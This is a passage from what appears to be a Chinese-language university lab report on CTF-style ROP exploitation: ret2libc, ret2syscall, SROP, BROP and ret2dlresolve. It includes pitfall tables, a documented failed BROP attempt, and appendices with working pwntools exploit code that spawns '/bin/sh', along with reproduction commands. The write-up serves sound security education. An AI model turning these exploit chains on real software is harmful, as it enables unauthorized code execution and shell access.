| ret2libc3 二阶段怎么回到输入点 | 返回 `main` / 返回 `gets@plt` / `ret2dlresolve` | 返回 `main` 最省事，但要处理 `and esp,0xfffffff0` 带来的偏移变化；`ret2dlresolve` 不需要泄漏，但链条和构造复杂得多 |
| ret2syscall 用哪种陷入方式 | `int 0x80` / `sysenter` / `syscall`（64 位） | 32 位题用 `int 0x80` 最稳；`sysenter` 在部分内核/qemu 上行为不一致 |
| SROP 的 `rax=15` 怎么来 | `read` 返回值 / `pop rax` / 已有的 `mov rax, imm` | 本题三样只有第一样有；如果程序里有 `pop rax`，SROP 反而更简单 |
| 地址怎么来 | 硬编码（无 PIE）/ 泄漏 / 爆破 | 无 PIE 时硬编码最省事，但脚本换题就废；本报告统一用"从 ELF 解析 + 断言"，兼顾可读性与可复现 |

一个具体的对比例子：ret2libc3 的第二阶段，如果按"返回 `main`"的常规写法、把填充固定成 `0x70`，脚本会在第二阶段静默崩溃（SIGSEGV，且没有任何输出）。改成"按 `0x68/0x70` 依次尝试并报告命中值"之后，脚本不但能跑通，还把这个对齐差异变成了报告里的一段分析。**失败现象本身也是信息**——只看"能不能 getshell"会漏掉这类知识。

## 6.3 工程实践与踩过的坑

| 坑 | 现象 | 原因 | 处理 |
|---|---|---|---|
| 行缓冲吞输入 | 链上的 `gets` 读不到数据 | 题目 `setvbuf(stdin, 0, 1, 0)` 是行缓冲，两行输入被第一个 `gets` 一起吸进 stdio 缓冲区 | payload 与后续输入错开时间发送，`prove()` 里加延迟 |
| 栈对齐偏移变化 | 第二阶段 SIGSEGV、无输出 | `main` 里 `and esp,0xfffffff0`，第二次进入时对齐差 8 字节 | 按 `0x68/0x70` 尝试并报告命中值 |
| `sigcontext` 长度 | 前两段成功，最后 `execve` 失败 | pwntools 4.15 的 amd64 帧是 304 字节，`"/bin/sh"` 放 0x120 会被覆盖 | 字符串挪到 0x200 |
| libc 版本不匹配 | 泄漏出来的 base 不是页对齐，或偏移对不上 | 题目自带 2.23，容器是 2.35 | 显式用 2.23 的 `ld.so` + 题目自带 `libc.so`；加页对齐断言 |
| 32 位目标无法 ptrace | `gdb` 附加不上 | 宿主是 aarch64，i386 靠 qemu 模拟 | 用 `qemu-i386 -g` 的 gdbstub + `gdb-multiarch` |
| Rosetta 不支持 `rt_sigreturn` | SROP 在容器里 SIGSEGV | Rosetta 的 syscall 模拟不完整 | 换原生 x86_64 复现，并在报告中说明 |

## 6.4 一次没跑通的尝试：BROP

中级题里的 BROP（Blind ROP）也试了一遍，结论是"方法对、本机跑不完"，如实记一笔：

| 步骤 | 状态 | 说明 |
|---|---|---|
| 溢出偏移 | ✅ | 逐个加长输入，直到不再打印 "No password" |
| stop gadget | ✅ | 找一个能让子进程卡住的地址，用来判断"控制流跳过去了" |
| BROP gadget | ✅ | `__libc_csu_init` 的 6 个 pop；其 +9 字节处正好解码出 `pop rdi; ret` |
| puts@plt 盲扫 | ❌ | 8192 个候选 × 每次 0.2s 以上；并发到 24 时容器直接被 OOM 杀掉 |
| 泄漏 → system | 未执行 | 前一步没收敛 |

实现放在 `exp/brop.py`，fork 服务器在 `env/brop_server.py`，探测记录在 `docs/evidence/brop_probe.txt`。
**BROP 的每一步都依赖"打崩—重连"的稳定性，本机的容器资源撑不住这种量级的暴力探测**；
真要跑，得换到能长时间稳定 fork 的环境，并把单次探测压到毫秒级。

## 6.5 Best practice 清单

这些题走完，留下这几条可复用的习惯：

1. **偏移用 gdb 实测，不用别人的注释。** 同一个源码在不同编译选项下，`ebp - buf` 可能不同；本题的 `and esp,-16` 更是让"同一个 `main`"两次进入有两个偏移。
2. **地址从 ELF 里解析，关键常量加断言。** 脚本里 `need("system@plt", x, 0x8048490)` 这样的断言，既验证了理解，又保证换题时立刻失败而不是悄悄跑偏。
3. **每一步都留证据。** 每道题一份 `docs/evidence/*.log`，报告里的输出都是脚本跑出来的原文，不手抄。
4. **区分"能跑"和"懂了"。** 能 getshell 只说明 payload 对了；能解释"为什么这 4 个字节在这个位置"才算懂。
5. **环境本身是实验的一部分。** 记录清楚 qemu/Rosetta 的差异、libc 版本、内核版本，别人才能复现；这比"我这边能跑"有价值得多。
6. **给失败留位置。** 报告里保留了对齐坑、`sigcontext` 长度坑的排查过程——这些恰恰是这道题最有信息量的部分。

# 7 参考资料

1. CTF Wiki，*基本 ROP*：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/
2. CTF Wiki，*中级 ROP*：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/
3. CTF Wiki，*高级 ROP / SROP*：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/srop/
4. CTF Wiki 题目仓库：https://github.com/ctf-wiki/ctf-challenges （`pwn/linux/user-mode/stackoverflow/`）
5. 《软件与系统安全》实验 2A & 2B 讲解，刘鹏，2026 年 11 月 26 日
6. Nightmare，*ROP*：https://guyinatuxedo.github.io/rop.html
7. pwntools 文档，`SigreturnFrame`：https://docs.pwntools.com/en/stable/rop/srop.html
8. Linux 内核源码，`arch/x86/kernel/signal.c`（`rt_sigframe`、`__setup_rt_frame`、`sys_rt_sigreturn`）
9. `man 2 sigreturn`、`man 7 signal`

# 附录 A　关键代码

**A.1 `exp/ret2libc3.py`：二阶段 + 偏移适配**

```python
def attempt(second_offset: int):
    """按给定偏移跑完两个阶段；成功则返回仍可交互的 shell。"""
    elf = load(BIN)
    libc = ELF(str(Path(elf.path).parent / "libc.so"), checksec=False)
    sh = launch_with_libc(BIN, LIBC, LD)
    leak = stage1(sh, elf)
    libc_base = leak - libc.symbols["puts"]
    if libc_base & 0xFFF:
        raise SystemExit(f"[!] libc base {libc_base:#x} 未按页对齐，libc 版本不匹配")
    system = libc_base + libc.symbols["system"]
    binsh = libc_base + next(libc.search(b"/bin/sh\x00"))
    sh.recvuntil(b"Can you find it !?")
    sh.sendline(flat(b"A" * second_offset, system, 0xDEADBEEF, binsh))
    sleep(0.5)
    sh.sendline(b"echo " + MARK)
    if MARK not in sh.recvrepeat(1.5):
        sh.close()
        return None
    return sh
```

**A.2 `exp/srop_smallest.py`：三段式核心**

```python
def leak_stack(sh) -> int:
    sh.send(p64(START) * 3)
    sleep(0.3)                       # 每次 read 只该拿到一次 send 的内容
    sh.send(b"\xb3")                 # 0x4000b0 → 0x4000b3，跳过 xor rax,rax
    leak = sh.recv(timeout=3)
    return u64(leak[8:16])

frame = SigreturnFrame()             # 第一段：read(0, stack, 0x400)
frame.rax = constants.SYS_read
frame.rdi = 0
frame.rsi = stack_addr
frame.rdx = 0x400
frame.rsp = stack_addr
frame.rip = SYSCALL_RET
sh.send(p64(START) + b"a" * 8 + bytes(frame))
sh.send(p64(SYSCALL_RET) + b"\x00" * 7)      # read 返回 15 → rax = 15

frame2 = SigreturnFrame()            # 第二段：execve("/bin/sh", 0, 0)
frame2.rax = constants.SYS_execve
frame2.rdi = stack_addr + SH_OFF
frame2.rsi = frame2.rdx = 0
frame2.rsp = stack_addr
frame2.rip = SYSCALL_RET
payload = (p64(START) + b"b" * 8 + bytes(frame2)).ljust(SH_OFF, b"\x00") + b"/bin/sh\x00"
sh.send(payload)
sh.send(p64(SYSCALL_RET) + b"\x00" * 7)
```

完整的 7 个脚本见 `exp/` 目录，公共工具在 `exp/common.py`。

# 附录 B　复现步骤

```bash
# 1. 构建实验镜像（amd64 用户态 + i386 multilib + qemu-user）
./env/build.sh

# 2. 看保护机制 / 关键符号
./env/run.sh python3 env/checksec.py --table

# 3. 跑基础题（以 ret2text 为例，其余同理）
./env/run.sh python3 exp/ret2text.py
./env/run.sh python3 exp/ret2shellcode.py
./env/run.sh python3 exp/ret2syscall.py
./env/run.sh python3 exp/ret2libc1.py
./env/run.sh python3 exp/ret2libc2.py
./env/run.sh python3 exp/ret2libc3.py

# 高级题二：ret2dlresolve（三种 RELRO 变体）
./env/run.sh python3 exp/ret2dlresolve.py no-relro
./env/run.sh python3 exp/ret2dlresolve.py partial
./env/run.sh python3 exp/ret2dlresolve.py full      # 对照组：Full RELRO 下不可用

# 4. 实测 buf 到 ebp 的偏移
./env/gdb_offset.sh

# 5. SROP（需要原生 x86_64 内核；本机 Docker 会因 Rosetta 失败）
python3 exp/srop_smallest.py

# 6. 重新生成报告插图
python3 docs/make_figures.py

# 7. 录制演示视频并生成字幕版 MP4
# 第 12 步展示在原生 x86_64 Linux 上采集的 SROP 运行日志，非本机现场执行
./media/make_video.sh
```
